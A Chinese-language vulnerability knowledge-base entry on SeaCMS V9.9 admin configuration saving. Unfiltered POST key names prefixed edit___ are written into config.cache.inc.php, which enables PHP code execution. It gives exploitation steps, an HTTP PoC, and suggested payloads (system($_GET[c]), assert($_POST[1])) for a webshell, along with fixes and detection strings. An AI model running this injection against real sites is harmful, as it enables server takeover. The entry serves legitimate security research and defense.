---
id: web-php-rce-seacms-admin-config-edit-key-name-config-write
title: SeaCMS 后台 admin_config.php 保存配置只过滤值不过滤键名：edit___ 前缀 POST 键注入 $configstr 写入 config.cache.inc.php 代码执行
type: scenario
domain: web
path: web/php/rce
technique: seacms-admin-config-edit-key-name-config-write-rce
tags:
- php
- seacms
- cms
- file-write
- code-injection
- config-write
- backend
- rce
- code-audit
cve: []
severity: high
confidence: high
status: verified
affected_versions: SeaCMS V9.9（原文称某cms V9.9）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1287
  verified_at: '2026-12-15T05:17:58+08:00'
  notes: 已对照原文及 25 张图核对：admin_config.php 第75-90行 edit___ 前缀键处理（图15/16）、$configstr 拼接与 fwrite 到 data/config.cache.inc.php（图12-14）、写后配置截图 $a;phpinfo();// = '1';（图18）均与原文一致；值做转义而键名原样拼入、键名注入成立。dedup 候选 admin_config_mark（值侧转义反转写 inc_photowatermark_config.php）文件/输出路径/注入机制不同，非同一链，保留理由成立；affected_versions 初稿 SeaCMS V9.9 与原文一致未改动；无来源字段，路径合法。未验证点：PoC 未复跑。
url: /docs/web/php/rce/web-php-rce-seacms-admin-config-edit-key-name-config-write/
draft: false
kb_aliases:
- SeaCMS 配置写马
- config.cache.inc.php 代码注入
- edit___ 键名注入
- admin_config.php getshell
- 海洋CMS 后台配置项键名 RCE
- configstr 拼接注入
---

## 一句话结论

SeaCMS V9.9 后台 `admin_config.php` 保存配置时 `foreach($_POST as $k=>$v)` 只处理 `m_ereg("^edit___",$k)` 的字段：去掉 `edit___` 前缀后的 `$k` 不做任何过滤，就被拼进 `$configstr .= "\${$k} = '{$v}';\r\n"` 并 `fwrite` 到固定路径 `data/config.cache.inc.php`；值 `$v` 虽做了单引号/反斜杠转义，但键名可控即足以在生成的 PHP 中注入语句——POST 键 `edit___a;phpinfo();//=1` 会写出 `$a;phpinfo();// = '1';`，访问/包含该配置文件即执行任意 PHP。

## 原理

- **伪全局变量**：`foreach($_POST as $k=>$v) ${$k} = _RunMagicQuotes(&$v)`（`addslashes`）；配置保存循环里的 `$$k` 就是该 POST 键对应的、经 addslashes 的值。
- **保存逻辑（约 75-90 行）**：`foreach($_POST as $k=>$v)` → `if(m_ereg("^edit___",$k))`：值 `$v` 取 `$$k`（数组则 `implode`）后 `stripslashes` + `str_replace` 转义单引号/反斜杠 + `cn_substr(...,500)`；然后 `$k = m_ereg_replace("^edit___","",$k);`（只去前缀，无其它过滤）→ `$configstr .= "\${$k} = '{$v}';\r\n";`。
- **写入固定文件**：`$configfile = sea_DATA.'/config.cache.inc.php'`；`$fp=fopen($configfile,'w'); flock($fp,3); fwrite($fp,"<"."?php\r\n"); fwrite($fp,$configstr); fwrite($fp,"?".">"); fclose($fp);`。
- **键名注入**：`$k` 原样作为生成 PHP 的变量名，`;`、`(`、`)`、`/` 都不被处理。`edit___a;phpinfo();//=1` → `$k="a;phpinfo();//"`、`$v="1"` → 写入 `$a;phpinfo();// = '1';`：`$a;` 是合法表达式语句，`phpinfo();` 执行，`//` 把 `= '1';` 注释掉（原文配置截图实见）。
- **为什么成立**：开发者把防御全部押在“值”的引号转义上（防闭合单引号），却没意识到变量名同样来自用户输入且完全未过滤；值过滤再严，键名注入绕开一切。
- **触发时机**：配置文件被 include（前台任意请求加载 `config.cache.inc.php` 时即执行）或直接访问 `/data/config.cache.inc.php`。

## 触发条件

- SeaCMS V9.9 后台管理员会话（`admin_config.php` 需后台鉴权）。
- `data/` 可写，`data/config.cache.inc.php` 可被 Web 访问或随普通页面 include。
- PHP 允许 POST 字段名含 `;` `(` `)` `/` 等字符（URL 编码提交即可）。

## 利用步骤

1. 登录后台，进入系统配置/参数设置页面对应的保存请求（`admin_config.php`）。
2. 在正常配置字段之外增加一个字段：键 `edit___a;phpinfo();//`，值 `1`（原文字面 `&edit___a;phpinfo();//=1`）。
3. 服务端保存后写出 `data/config.cache.inc.php`，其中出现 `$a;phpinfo();// = '1';`（原文截图）。
4. 访问 `/data/config.cache.inc.php`（或任何会加载配置的页面），`phpinfo()` 执行。
5. 将 `phpinfo();` 换为 `system($_GET[c]);`、`assert($_POST[1]);` 或写一句话，即 getshell。
6. 修复后删除被篡改的 `config.cache.inc.php` 并轮换后台口令。

## PoC

```http
POST /seacms/admin/admin_config.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <后台管理员会话>

edit___a%3Bphpinfo()%3B%2F%2F=1&<其余必需配置项照常提交>
```

写入后的 `config.cache.inc.php` 片段（原文截图）：

```php
<?php
$cfg_df_style = 'default';
$cfg_df_html = 'html';
$cfg_ads_dir = 'ads';
$cfg_upload_dir = 'uploads';
$cfg_backup_dir = 'bdata';
$a;phpinfo();// = '1';
?>
```

说明：请求字段名即 `edit___a;phpinfo();//`（原文写作 `&edit___a;phpinfo();//=1`，实际发送需 URL 编码 `;` 与 `/`）；原文未给最终 getshell 命令，只验证了 `phpinfo()`。

## 变体与关联

- 同 CMS 其他写入型 RCE：[[web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write]]（水印设置写 `inc_photowatermark_config.php`，addslashes 后删单引号造成转义反转）、[[web-php-rce-seacms-admin-ping-post-write-php-code]]（12.9 admin_ping 写 `data/admin/ping.php`）、[[web-php-rce-seacms-admin-cron-filename-txt-include]]（计划任务 include 组合链）。
- 同类“配置写入未过滤字段名/值”RCE：[[web-php-rce-nzcms-wxpay-config-const-injection-webshell]]、[[web-php-rce-phpyun-backend-config-index-fwrite-webshell]]。
- 入口机制关联：[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]（同 CMS 伪全局变量/变量覆盖）。
- 同篇其余漏洞：[[web-generic-sqli-seacms-v99-admin-unquoted-concat-leftselect-eid]]、[[web-php-rce-seacms-comment-page-negative-limit-error-trace-url-breakout]]。

## 检测与防御

- 代码修复：变量名/配置项名用白名单（仅 `[A-Za-z0-9_]`）校验，拒绝把用户输入当变量名；配置内容用 `var_export`/序列化生成，不要手拼 PHP 源码；只在固定已知字段清单内取值。
- 检测：`data/config.cache.inc.php` 出现 `;phpinfo`、`system`、`eval`、`assert` 等异常语句或长度突变；后台保存请求的 POST 字段名含 `;`、`(`、`)`、`/`；文件写入时间与后台操作关联。
- 防御：升级 SeaCMS；后台限 IP/强口令；禁止直接访问 `data/` 下配置/缓存文件（Web 服务器规则）；收紧 `data/` 写权限；对后台配置保存做二次确认与审计。
